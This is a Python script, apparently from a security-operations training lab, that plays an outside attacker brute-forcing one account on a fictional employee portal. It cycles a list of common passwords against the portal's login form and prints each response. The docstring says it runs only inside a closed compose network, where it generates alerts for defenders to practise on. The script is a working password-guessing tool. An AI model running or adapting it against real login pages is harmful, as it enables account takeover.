"""An outside attacker who guesses passwords on the employee portal, until Ctrl+C.

It only works in the closed network of `compose.yaml`: the portal is a fixed name there, and that
network has no way to the internet.
"""

import argparse
import sys
import time
from datetime import UTC, datetime
from http.client import HTTPConnection, HTTPException
from itertools import cycle
from urllib.parse import urlencode

HOST, PORT = "app-01.astervale.example", 8080
ACCOUNT = "youssef.berrada"  # the account in the brute-force alert
GUESSES = (
    "123456", "password", "Password1", "welcome", "Welcome2026", "admin123", "qwerty", "letmein",
    "AsterVale1", "astervale2026", "Summer2026", "Winter2026", "youssef", "Youssef123", "changeme",
)  # fmt: skip
YELLOW, RED, GREEN = 33, 31, 32
ANSWERS = {
    401: ("wrong password", YELLOW),
    403: ("REFUSED, this address is blocked", RED),
    503: ("REFUSED, the server is isolated", RED),
    303: ("SIGNED IN", GREEN),
}


def guess(password: str) -> tuple[int | None, str]:
    """The status of the answer, and the address that the portal sees. No status: no answer."""
    connection = HTTPConnection(HOST, PORT, timeout=5)
    try:
        connection.connect()
        address = connection.sock.getsockname()[0]
        body = urlencode({"username": ACCOUNT, "password": password})
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        connection.request("POST", "/login", body, headers)
        return connection.getresponse().status, address
    except (OSError, HTTPException):
        return None, "–"
    finally:
        connection.close()


def main(arguments: list[str]) -> None:
    parser = argparse.ArgumentParser(prog="python -m cybersoc.portal.attacker")
    parser.add_argument("--every", type=float, default=2.0, help="seconds between two attempts")
    parser.add_argument("--attempts", type=int, default=0, help="stop after this many, 0 for never")
    options = parser.parse_args(arguments)
    print(f"Guessing the password of {ACCOUNT} on http://{HOST}:{PORT}. Stop with Ctrl+C.")
    try:
        for number, password in enumerate(cycle(GUESSES), start=1):
            status, address = guess(password)
            text, color = ANSWERS.get(status, ("no answer", RED))
            if sys.stdout.isatty():
                text = f"\033[1;{color}m{text}\033[0m"
            now = datetime.now(UTC)
            print(f"{now:%H:%M:%S}  {number:>4}  from {address}  {password:<14} {text}", flush=True)
            if number == options.attempts:
                break
            time.sleep(max(options.every, 0.2))
    except KeyboardInterrupt:
        print("\nStopped.")


if __name__ == "__main__":
    main(sys.argv[1:])
